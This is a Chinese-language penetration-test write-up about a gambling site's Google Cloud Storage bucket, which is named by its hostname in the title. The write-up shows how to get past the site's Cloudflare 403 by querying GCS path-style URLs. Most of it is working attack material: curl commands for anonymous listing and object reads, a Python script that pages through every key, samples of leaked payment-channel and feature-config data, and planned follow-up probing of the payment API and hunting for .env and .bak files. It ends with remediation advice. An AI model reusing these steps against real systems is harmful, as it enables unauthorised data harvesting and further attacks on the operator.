## GCS 桶 cms-ui-data-hl.sahara.editec-online.com 匿名 ListBucket —— 域名侧 CF 403 的 path-style 绕过

### 摘要
目标博彩站点前端（SPA）的 CMS 数据源是一个域名型 GCS 桶：**bucket 名 = 完整 host**。
该 host 以 CNAME 挂在 Cloudflare 后面，CF 对名字里带 `-hl` 的主机有一致性拦截，
任何路径都返回 4550B 的 `403 Attention Required! | Cloudflare`，单看前台会误判「桶私有」。

实际桶 ACL 授予了 `allUsers` 的 `storage.objects.list` + `storage.objects.get`。
GCS 另有 `https://storage.googleapis.com/<bucket>/<object>` 的 path-style 入口，
该域名不在 CF 规则内，请求直达桶的 IAM 判定，于是：

- 匿名 `ListBucket` 成功（首屏 1000 Key，`IsTruncated=true` + `NextMarker` 可无限翻页）；
- 匿名 `GetObject` 成功（各国 payments / feature-configs / layouts 等业务 JSON 直读）；
- 写入被 IAM 拒绝（`storage.objects.create` 403），属**匿名只读信息泄露**。

同 zone 的同族桶 `cms-ui-data-prd.<operator-domain>` 域名侧**本就是 200**，
说明「桶对 allUsers 开放 list/get」是环境级默认配置，不是单点漏配；
`-hl` 只是被 CF 规则额外遮住，绕过 ≠ 提权，绕过的是前置 WAF 而非桶权限。

### 入口
```
https://cms-ui-data-hl.<operator-domain>/                       # 前台，CF 403（4550B）
https://storage.googleapis.com/cms-ui-data-hl.<operator-domain>/ # 绕过入口，200 ListBucket
https://cms-ui-data-prd.<operator-domain>/                       # 同族对照，直接 200 / 424743B
```
桶名来源：SPA 主 bundle（`main.<hash>.esm.js`）里的 `cmsApiEndpoint` / `apiBase`；
或页面 / HAR 中的 `*.storage.googleapis.com/<bucket>`、`<bucket>.storage.googleapis.com`。
域名型桶的桶名就是完整 host，可直接拼。

### 前置条件
- 零 Cookie / 零 Authorization / 零签名，全程只读 GET。
- 能访问 443；本机有系统代理时必须 `--noproxy '*'` 直连复测（mitm 会改写/截断 XML，污染判定）。
- 桶 ACL 授予 `allUsers storage.objects.list`（列举）和/或 `storage.objects.get`（读对象）。
- 已知或可猜的环境后缀：`-prd`（生产）、`-hl`、`-dev1` / `-dev2` / `-stg` 等同族 staging 桶逐个试。

### 步骤

#### 1) 前台基线：确认是 CF 拦，而不是桶私有
```bash
curl -sk --noproxy '*' -o /dev/null \
     -w '%{http_code} %{size_download}\n' \
     'https://cms-ui-data-hl.<operator-domain>/'
# 403 4550
# server: cloudflare
# <title>Attention Required! | Cloudflare</title>
# Sorry, you have been blocked
```
只拿这一发会误判；务必继续走 path-style。

#### 2) path-style 直连 GCS（一发定性）
```bash
curl -s --noproxy '*' -D - \
  'https://storage.googleapis.com/cms-ui-data-hl.<operator-domain>/?max-keys=5'
```
```xml
HTTP 200
content-type: application/xml
<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>cms-ui-data-hl.<operator-domain></Name>
  <Prefix></Prefix><Marker></Marker>
  <IsTruncated>true</IsTruncated>
  <Contents><Key>AO/banners/4159/desktop/en</Key><Generation>1791552588187920</Generation>…
```

#### 3) 枚举国家 / 业务前缀
```bash
curl -s --noproxy '*' \
  'https://storage.googleapis.com/cms-ui-data-hl.<operator-domain>/?delimiter=/' \
  | grep -o '<Prefix>[^<]*'
```
实测分布（40 页 × 1000 后仍 `IsTruncated=true`，累计 40000 Key）：

| 维度 | 观测值 |
|---|---|
| 顶层国家 | CD 19060、AO 14485、BJ 6098、CF 357 |
| 二级业务 | static-blocks 19624、casino-games 9300、promotions 2748、casino-game-providers 2159、sports 2048、casino-categories 1865、pages 1110、feature-configs 376、banners 338、layouts 126、payments 18 |
| 键名规律 | `<国家码>/<业务类型>/[<数字ID|slug>/]desktop|mobile/<语言>` |

#### 4) 匿名 GetObject（重点对象，键名可直接拼，不必先 list）
```bash
B='https://storage.googleapis.com/cms-ui-data-hl.<operator-domain>'
curl -s --noproxy '*' "$B/AO/payments/desktop/en"                              # 200 4933B
curl -s --noproxy '*' "$B/AO/feature-configs/bet-builder/desktop/en"           # 200 231B
curl -s --noproxy '*' "$B/CD/layouts/vertical/casino/desktop/en"               # 200 34599B
```
```json
// AO/payments/desktop/en
[{"mediaItemUri":"/images/media-items/en/ce0f64cf-….png",
  "name":"Pagaso","paymentId":219,"hasPhoneNumber":false},
 {"name":"AKI","paymentId":218},
 {"name":"Telopay Angola","paymentId":278}, …]
```
```json
// AO/feature-configs/bet-builder/desktop/en
{"key":"bet-builder","name":"BetBuilder","group":"UNGROUPED","active":true,
 "configs":{"sports":{"type":"LIST","key":"sports","value":["1","2","5"]},
            "enablePlayerMarkets":{"type":"BOOLEAN","value":true}}}
```
`CD/layouts/vertical/casino/desktop/en`（34599B）为赌场楼层/ribbon 运营布局
（popular、Featured_Games_Icon_Black 等）。

#### 5) 全量分页（XML v1 语义：marker / NextMarker）
```python
import urllib.request, re, urllib.parse
H = 'https://storage.googleapis.com/cms-ui-data-hl.<operator-domain>/'
marker, n = '', 0
while True:
    q = {'max-keys': '1000'}
    if marker: q['marker'] = marker
    d = urllib.request.urlopen(urllib.request.Request(
        H + '?' + urllib.parse.urlencode(q),
        headers={'User-Agent': 'Mozilla/5.0'}), timeout=30).read().decode('utf-8', 'replace')
    keys = re.findall(r'<Key>([^<]+)</Key>', d); n += len(keys)
    print(len(keys), keys[:2])
    m = re.search(r'<NextMarker>([^<]+)</NextMarker>', d)
    if '<IsTruncated>true' not in d or not m: break
    marker = urllib.parse.quote(m.group(1), safe='')
print('total', n)
```

#### 6) 阴性对照（必做，排除假阳性）
- 同 zone 中**不匹配 `-hl` 规则且没有 origin** 的主机（如 `zzqhl.<brand>.com`、`zzq-hlx.<brand>.com`）
  → `HTTP 530 error code: 1016`，既不出 200 也不出 403，说明前面的 200 是真实桶响应，不是拦截层伪造。
- 不存在的对象键 → `404 <Code>NoSuchKey</Code>`（排除 catch-all 全 200）。
- `?acl / ?cors / ?lifecycle / ?location / ?uploads` → 403 `storage.buckets.get`（无桶管理权）。
- `?policy` 会被 GCS 当成列表参数回键列表，**不要**误读成「桶策略泄露」。

### 判据
| 观察 | 判定 |
|---|---|
| 前台 403 + 4550B CF 页，storage.googleapis.com 同桶 200 + `<ListBucketResult>` + 真实 `<NextMarker>` | 匿名 ListBucket 成立 |
| `GetObject` 200 且 content-type 为业务类型（application/json、image/*） | 匿名 GetObject 成立 |
| 随机键 404 `NoSuchKey` | 非 catch-all，是真实桶 |
| 同 zone 不匹配规则主机 530 / 1016 | 拦截层行为正常，200 非伪造 |
| 列表 `AccessDenied` 但已知键 GET 200 | list 关、read 开 → 改走已知键直读 |
| `NoSuchBucket` | 桶名 / 区域错 |
| 返回站点 HTML 首页 | 该 host 只是 CDN 回落，不是桶前端 |

### 常见失败原因
1. **走系统代理**：XML 被改写/截断/体积异常 → 一律 `--noproxy '*'` 复测。
2. **只测前台**：CF 的 403 与桶私有在响应上无法区分，必须换 path-style 入口再判。
3. **用了 `?list-type=2` / JSON v2 `continuation-token`**：该桶走 XML v1 语义，
   用 `prefix=` / `delimiter=` / `marker=`，翻页看 `NextMarker`。
4. **CF 边缘缓存**：`cf-cache-status: HIT`、`cache-control: max-age=10`，短时间内重复翻页会拿到同一页
   → 带随机 query 或等 10s。
5. **把「主机 403」当成「桶私有」**：`-hl` 这类环境后缀常被 CF 规则单独点名，而 `-prd` 直连就是 200；
   同族桶应逐个试，不要由一台的 403 推断整个环境不开。

### 影响与后续
- 泄露面：19 国（CD/AO/BJ/CF …）× 22 类 CMS 对象——品牌素材、赌场游戏与供应商、
  促销活动、体育盘口、页面与布局、**支付渠道清单 + 内部 `paymentId`**、功能开关（bet-builder 等）。
- 后续复用：`paymentId` / 渠道名喂给支付接口探测与参数校验；
  `feature-configs` 暴露功能开关与阈值，可用于业务逻辑验证；
  Key 清单本身是找 `.json/.env/.bak/export` 的高价值字典。
- 定级 low～medium：匿名只读运营情报，无凭据、无写入、无用户数据。

### 修复
- 桶 IAM 移除 `allUsers` 的 `storage.objects.list`；只保留必要对象的 `get`，或改私有桶 + 签名 URL/CDN。
- 禁止桶根可列举；`-prd` / `-hl` / `-dev*` / `-stg` 全部按生产标准收紧（同权配置是最常见根因）。
- 前置 CF 拦截不能当作访问控制，权限必须在桶 IAM 层收口。